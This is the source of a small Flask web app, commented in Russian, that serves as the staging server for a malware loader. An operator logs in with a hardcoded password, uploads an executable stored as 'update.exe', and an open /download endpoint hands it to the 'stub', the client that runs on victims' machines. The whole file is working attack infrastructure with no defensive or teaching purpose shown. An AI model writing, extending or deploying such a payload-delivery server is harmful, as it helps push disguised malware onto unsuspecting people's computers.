import os
from flask import Flask, render_template, request, redirect, url_for, session, send_file

app = Flask(__name__, template_folder='templates')
app.secret_key = "bazax_super_secret_key_1337"

# ================== НАСТРОЙКИ ==================
PASSWORD = "n2027KyS"
UPLOAD_FOLDER = "payloads"
os.makedirs(UPLOAD_FOLDER, exist_ok=True)
PAYLOAD_PATH = os.path.join(UPLOAD_FOLDER, "update.exe")
# ===============================================

@app.route('/', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        if request.form.get('password') == PASSWORD:
            session['logged_in'] = True
            return redirect(url_for('panel'))
        return "Неверный пароль, лох"
    return render_template('login.html')

@app.route('/panel')
def panel():
    if not session.get('logged_in'):
        return redirect(url_for('login'))
    
    file_exists = os.path.exists(PAYLOAD_PATH)
    file_size = os.path.getsize(PAYLOAD_PATH) / 1024 / 1024 if file_exists else 0
    return render_template('panel.html', file_exists=file_exists, file_size=round(file_size, 2))

@app.route('/upload', methods=['POST'])
def upload():
    if not session.get('logged_in'):
        return redirect(url_for('login'))
    
    if 'file' not in request.files:
        return "Нет файла"
    
    file = request.files['file']
    if file.filename == '':
        return "Файл не выбран"
    
    if file:
        file.save(PAYLOAD_PATH)
        return redirect(url_for('panel'))

@app.route('/download')
def download():
    # Этот эндпоинт дергает стаб (клиент)
    if os.path.exists(PAYLOAD_PATH):
        return send_file(PAYLOAD_PATH, as_attachment=True)
    return "Файл не найден", 404

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
